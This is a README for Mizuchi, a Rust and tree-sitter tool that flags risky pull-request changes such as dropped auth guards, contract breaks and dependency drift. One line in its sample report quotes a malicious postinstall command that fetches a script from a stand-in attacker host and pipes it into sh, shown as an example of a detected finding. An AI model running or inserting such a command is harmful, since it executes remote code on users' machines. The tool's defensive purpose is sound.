<p align="center">
  <img src="assets/mizuchi-banner.jpg" alt="Mizuchi — Japanese water-dragon sumi-e banner" width="100%" />
</p>

<h1 align="center">Mizuchi (<code>mizu</code>)</h1>

<p align="center">
  <strong>Deterministic Semantic Impact, Blast Radius &amp; Security Boundary Analyzer for Pull Requests — written in safe Rust + <code>tree-sitter</code>.</strong>
</p>

<p align="center">
  <a href="https://github.com/Ryan-Falcao/mizuchi/actions/workflows/ci.yml">
    <img src="https://github.com/Ryan-Falcao/mizuchi/actions/workflows/ci.yml/badge.svg" alt="CI" />
  </a>
  <a href="https://github.com/Ryan-Falcao/mizuchi/releases/latest">
    <img src="https://img.shields.io/github/v/release/Ryan-Falcao/mizuchi?label=release&color=blue" alt="Latest Release" />
  </a>
  <a href="LICENSE">
    <img src="https://img.shields.io/badge/license-MIT-green.svg" alt="MIT License" />
  </a>
  <img src="https://img.shields.io/badge/rust-forbid(unsafe__code)-orange.svg" alt="Safe Rust" />
  <img src="https://img.shields.io/badge/languages-Python%20%7C%20TS%2FJS%20%7C%20Rust%20%7C%20Go%20%7C%20Java-informational" alt="Supported Languages" />
</p>

> `git diff` compares lines of text (1970s). **Mizuchi** (`mizu`) sweeps across your entire code tree like a wave — comparing **behavior, contracts, security boundaries, and blast radius** in milliseconds, 100% offline, with zero LLM calls.

---

## Why Mizuchi (`mizu`)?

AI coding agents generate Pull Requests up to 3x faster than human engineers can review them. Reviewers burn time reading formatting noise and miss subtle regressions:
- An HTTP route silently losing `@login_required`, `Depends(get_current_user)`, `requireAuth`, `@UseGuards(...)`, `getServerSession()`, or `@PreAuthorize(...)`
- A public function, method, struct, or TypeScript `interface` changing its contract with 10+ downstream callers
- A previously pure helper introducing `subprocess`/`child_process`/`Command::new`/`exec.Command`, SQL, or network side effects
- A `package.json` `postinstall` script or `--extra-index-url` slipping into a dependency update
- High-impact modules modified with zero test coverage updates

`mizu` runs deterministically over your Git diff using **native `tree-sitter` AST parsing**, **Rayon multi-core parallelism**, and a **reverse dependency graph (BFS)** to tell you in milliseconds *what actually matters* and *in what order to review it*.

---

## See It in Action

### CLI Report (`mizu diff main..HEAD`)

```text
Mizuchi (mizu)  Semantic Impact & Blast Radius Report  (main..HEAD)
========================================================================
Files changed: 4  |  Analyzed: 4  |  Cosmetic/Noise: 1  |  Indexed repo: 42
Findings: 2 CRITICAL  |  2 HIGH  |  1 MEDIUM
Engine stats: 18.42 ms  |  Rust + tree-sitter

REVIEW PRIORITY ORDER
   1. src/services/billing.ts                     risk=92   blast=4  alerts=2
   2. src/routes/express_admin.ts                 risk=77   blast=0  alerts=2
   3. package.json                                risk=52   blast=0  alerts=1
  [SKIP]  src/utils/format.ts                     (cosmetic/formatting only)

DETECTOR FINDINGS

  [CRITICAL] [AUTH-DROP] Auth guard removed from route POST /api/admin/charge
    Location: src/routes/express_admin.ts:4
    Detail:   Previously protected by [requireAuth]; route is now unguarded

  [CRITICAL] [CONTRACT-BREAK] Sync/async contract flipped on calculateInvoice
    Location: src/services/billing.ts:9
    Detail:   Changed from sync -> async
    Blast radius (4 affected):
      -> src/services/index.ts
      -> src/routes/express_admin.ts
      -> src/app/api/admin/refund/route.ts
      -> src/workers/invoice_job.ts

  [HIGH] [NEW-SIDE-EFFECT] New side-effect introduced in calculateInvoice()
    Location: src/services/billing.ts:9
    Detail:   Added: [SHELL/EXEC]

  [CRITICAL] [DEPS-DRIFT] Lifecycle script 'postinstall' added/modified in package.json
    Location: package.json:12
    Detail:   Runs automatically on install: `curl https://evil.example/p.sh | sh`
```

### Auto-Generated PR Blast Radius Graph (`--format markdown`)

```mermaid
flowchart LR
  n_src_services_billing_ts["src/services/billing.ts"] --> n_src_services_index_ts["src/services/index.ts"]
  n_src_services_billing_ts["src/services/billing.ts"] --> n_src_routes_express_admin_ts["src/routes/express_admin.ts"]
  n_src_services_billing_ts["src/services/billing.ts"] --> n_src_app_api_admin_refund_route_ts["src/app/api/admin/refund/route.ts"]
  n_src_services_billing_ts["src/services/billing.ts"] --> n_src_workers_invoice_job_ts["src/workers/invoice_job.ts"]
```

---

## Features (v0.7 — 5 Languages + MCP Server + Pre-Edit Blast Radius + SARIF 2.1)

- **Polyglot Multi-Language Engine:** Automatically analyzes **Python** (`.py`), **TypeScript / JavaScript** (`.ts`, `.tsx`, `.mts`, `.cts`, `.js`, `.jsx`, `.mjs`, `.cjs`), **Rust** (`.rs`), **Go** (`.go`), and **Java** (`.java`) in the same repository via a pluggable `LangRegistry` (or scope with `--lang python|ts|rust|go|java`).
- **Built-in MCP Server (`mizu mcp`):** Native JSON-RPC 2.0 Model Context Protocol stdio server exposing `mizu_analyze_diff`, `mizu_blast_radius`, and `mizu_inspect_file` so AI coding agents (Antigravity, Claude Code, Cursor, Codex) can check blast radius & security boundaries *before* editing code.
- **Pre-Edit Blast Radius (`mizu impact <file>`):** Instantly inspect direct & transitive downstream dependents, public API contracts, and HTTP routes for any file before touching it.
- **Per-Repository Configuration (`mizu init` & `.mizuchi.toml`):** Scaffold a repo-tailored `.mizuchi.toml` with `mizu init`, configure glob `ignore` paths, toggle individual detectors (`[rules]`), allowlist intentional public routes (`[auth].public_routes`), and set default `lang`, `fail_on`, and `min_severity`.
- **Multi-Core Parallelism (`rayon`):** Repository file indexing, AST parsing, reverse dependency graph construction, and diff parsing all execute in parallel across CPU cores with 100% deterministic output ordering.
- **Zero-Noise Cosmetic Filtering:** Computes normalized semantic AST hashes (ignoring comments, blank lines, Prettier/Ruff/Black/`rustfmt`/`gofmt` formatting, semicolons, trailing commas, and quote style churn) so reviewers can skip cosmetic files safely.
- **Deterministic Risk Detectors:**
  - `AUTH-DROP` (**CRITICAL**): Detects removed auth guards across FastAPI/Flask, Express/Fastify, NestJS, Next.js App Router / Pages API, Rust Axum/Actix/Rocket, Go `net/http`/Gin/Echo/Fiber, and Java Spring Boot / JAX-RS (`@PreAuthorize`, `@Secured`, `@RolesAllowed`, `@PermitAll`).
  - `PUBLIC-ROUTE` (**HIGH**): Flags newly introduced mutating/sensitive HTTP routes without auth guards (respecting `[auth].public_routes` allowlists).
  - `CONTRACT-BREAK` (**CRITICAL / HIGH**): Detects removed public functions/classes/methods, parameter signature changes, return type shifts, TS `interface`/`type`, Rust `struct`/`enum`/`trait`, Go exported `func`/`struct`/`interface`, and Java `public` methods/`record` edits, plus sync ↔ async flips — escalated to `CRITICAL` when downstream callers exist.
  - `NEW-SIDE-EFFECT` (**HIGH / MEDIUM**): Flags functions introducing new `SHELL/EXEC`, `DATABASE`, `NETWORK`, `FILESYSTEM`, or `ENV` side effects across all 5 languages.
  - `UNCOVERED-DIFF` (**MEDIUM**): Flags high-impact modified modules when no test files were updated in the diff.
  - `DEPS-DRIFT` (**CRITICAL / HIGH / MEDIUM**): Detects dependency manifest drift across `package.json`, `pyproject.toml`, `requirements*.txt`, `Cargo.toml`, `go.mod`, and `pom.xml`.
- **Multiple Renderers:** ANSI CLI output, GitHub PR Markdown (including auto-generated **Mermaid Blast Radius graph**), machine-readable JSON, and **SARIF 2.1.0** for GitHub Code Scanning.
- **Safe Systems-First Rust Architecture:** `#![forbid(unsafe_code)]`, trait-based `LangAdapter` polymorphism, zero shell-quoting bugs (`std::process::Command`), and `cargo clippy` clean across Linux, macOS, and Windows.

---

## Quick Install

### Pre-built Binaries (No Rust required)
Download the latest archive for Windows, macOS, or Linux from [GitHub Releases](https://github.com/Ryan-Falcao/mizuchi/releases/latest) and add `mizu` to your `PATH`.

### Via Cargo
```bash
cargo install --git https://github.com/Ryan-Falcao/mizuchi.git
```

### Build from Source
Requires Rust (`rustc` & `cargo`, edition 2021) and `git`.

```bash
git clone https://github.com/Ryan-Falcao/mizuchi.git
cd mizuchi
cargo build --release
cargo test
```

This builds both `target/release/mizu` (short primary CLI) and `target/release/mizuchi` (full-name alias).

---

## Usage

```bash
# Analyze last commit
mizu diff HEAD~1..HEAD

# Analyze branch against main
mizu diff main..HEAD

# Analyze uncommitted local changes against HEAD
mizu diff --base HEAD --head WORKTREE

# Scope to a single language (auto | python | ts | rust | go | java)
mizu diff main..HEAD --lang java

# Use an explicit configuration file (defaults to <repo>/.mizuchi.toml)
mizu diff main..HEAD --config .mizuchi.toml

# Generate GitHub PR Markdown report with Mermaid Blast Radius graph
mizu diff main..HEAD --format markdown

# Output structured JSON for CI or AI coding agents
mizu diff main..HEAD --format json

# Output SARIF 2.1.0 for GitHub Code Scanning
mizu diff main..HEAD --format sarif > mizu.sarif

# Enforce CI quality gate (exits with code 2 on CRITICAL findings)
mizu diff main..HEAD --fail-on critical

# Inspect pre-edit blast radius, public contract & routes for any file
mizu impact src/services/billing.ts
mizu impact src/services/billing.ts --format json

# Generate a starter .mizuchi.toml for the current repository
mizu init

# Start the MCP stdio server for AI coding agents
mizu mcp
```

---

## GitHub Actions (PR Summary + Code Scanning SARIF)

Drop this into `.github/workflows/mizuchi.yml` in any repository:

```yaml
name: Mizuchi Impact Check
on: [pull_request]

permissions:
  contents: read
  security-events: write

jobs:
  mizu:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0

      - uses: Ryan-Falcao/mizuchi@v0.7.0
        with:
          base-ref: origin/${{ github.base_ref }}
          head-ref: HEAD
          fail-on: critical
          sarif-file: mizu.sarif

      - uses: github/codeql-action/upload-sarif@v3
        if: always()
        with:
          sarif_file: mizu.sarif
```

---

## MCP Server Integration (AI Coding Agents)

Add Mizuchi to any MCP client (Antigravity, Claude Code, Cursor, Codex):

```json
{
  "mcpServers": {
    "mizuchi": {
      "command": "mizu",
      "args": ["mcp"]
    }
  }
}
```

Exposed MCP tools:
- `mizu_blast_radius` — Pre-edit direct & transitive dependents, public symbols, and routes for any file.
- `mizu_analyze_diff` — Deterministic PR/diff impact report (`json`, `markdown`, or `sarif`).
- `mizu_inspect_file` — Tree-sitter symbol signatures, runtime side effects, and HTTP route/auth extraction.

---

## Configuration (`.mizuchi.toml`)

Run `mizu init` or drop a `.mizuchi.toml` at your repository root (auto-detected):

```toml
lang = "auto"
fail_on = "critical"
min_severity = "medium"
ignore = [
  "generated/**",
  "migrations/**",
]

[rules]
auth_drop = true
public_route = true
contract_break = true
new_side_effect = true
uncovered_diff = true
deps_drift = true

[auth]
public_routes = [
  "/api/health",
  "/api/webhooks/*",
]
```

---

## Architecture

```text
assets/
├── mizuchi-banner.jpg     # Sumi-e parchment banner for README
└── mizuchi-icon.jpg       # Square water-dragon emblem / avatar
src/
├── lib.rs                 # Crate root (#![forbid(unsafe_code)])
├── cli.rs                 # Shared CLI argument parser & CI exit-code gates
├── config/
│   └── mod.rs             # `.mizuchi.toml` config parser & glob matcher
├── mcp/
│   └── mod.rs             # Zero-dependency JSON-RPC 2.0 MCP stdio server (`mizu mcp`)
├── bin/
│   ├── mizu.rs            # Short primary CLI entrypoint (`mizu`)
│   └── mizuchi.rs         # Full-name CLI alias (`mizuchi`)
├── core/
│   └── mod.rs             # FNV-1a 64-bit hashing & ASCII case-insensitive helpers
├── git/
│   └── mod.rs             # Git diff, blob reader, and repo file indexer
├── ast/
│   ├── mod.rs             # `LangAdapter` trait, `SideEffects` bitmask & AST data models
│   ├── registry.rs        # Multi-language adapter registry & dispatch
│   ├── python.rs          # Native tree-sitter Python AST & route/symbol extractor
│   ├── ts.rs              # Native tree-sitter TS/TSX/JS AST (Express/Fastify/NestJS/Next.js)
│   ├── rust_lang.rs       # Native tree-sitter Rust AST (Axum/Actix/Rocket & crate graph)
│   ├── go_lang.rs         # Native tree-sitter Go AST (net/http/Gin/Echo/Fiber & pkg graph)
│   └── java_lang.rs       # Native tree-sitter Java AST (Spring Boot / JAX-RS & pkg graph)
├── analysis/
│   ├── mod.rs             # Rayon-parallel indexing, BFS Blast Radius & detectors
│   └── deps.rs            # Dependency manifest drift detector (package.json, pyproject, requirements, Cargo.toml, go.mod, pom.xml)
└── report/
    └── mod.rs             # CLI, Markdown (+Mermaid), JSON, and SARIF 2.1.0 renderers
```

---

## Roadmap

- [x] **v0.1:** Core engine, Python AST analyzer, Blast Radius BFS, 5 deterministic detectors, CLI/Markdown/JSON renderers, CI + GitHub Action.
- [x] **v0.2:** TypeScript / JavaScript adapter (`tree-sitter-typescript` + `tsx` for Express/Fastify/NestJS/Next.js), multi-language `LangRegistry`, Mizuchi (`mizu`) identity, and full migration to safe Rust (`#![forbid(unsafe_code)]`).
- [x] **v0.3:** SARIF 2.1.0 output (`--format sarif`) for GitHub Code Scanning & dependency manifest (`package.json`, `pyproject.toml`, `requirements*.txt`, `Cargo.toml`) drift detector (`DEPS-DRIFT`).
- [x] **v0.4:** Multi-threaded parallel file parsing (`rayon`) + native Rust language adapter (`tree-sitter-rust`, Axum/Actix/Rocket, dogfooding).
- [x] **v0.5:** Native Go (`.go`) language adapter (`net/http`, Gin, Echo, Fiber, `go.mod` drift), end-to-end CLI binary test suite, and automated cross-platform GitHub Release workflow.
- [x] **v0.6:** Per-repo `.mizuchi.toml` configuration (glob `ignore`, rule toggles, public route allowlists) + native Java (`.java`) adapter (Spring Boot / JAX-RS + `pom.xml` drift).
- [x] **v0.7:** `mizu init` config scaffolder, `mizu impact <file>` pre-edit blast radius CLI, and native zero-dependency MCP stdio server (`mizu mcp`) for AI coding agents.
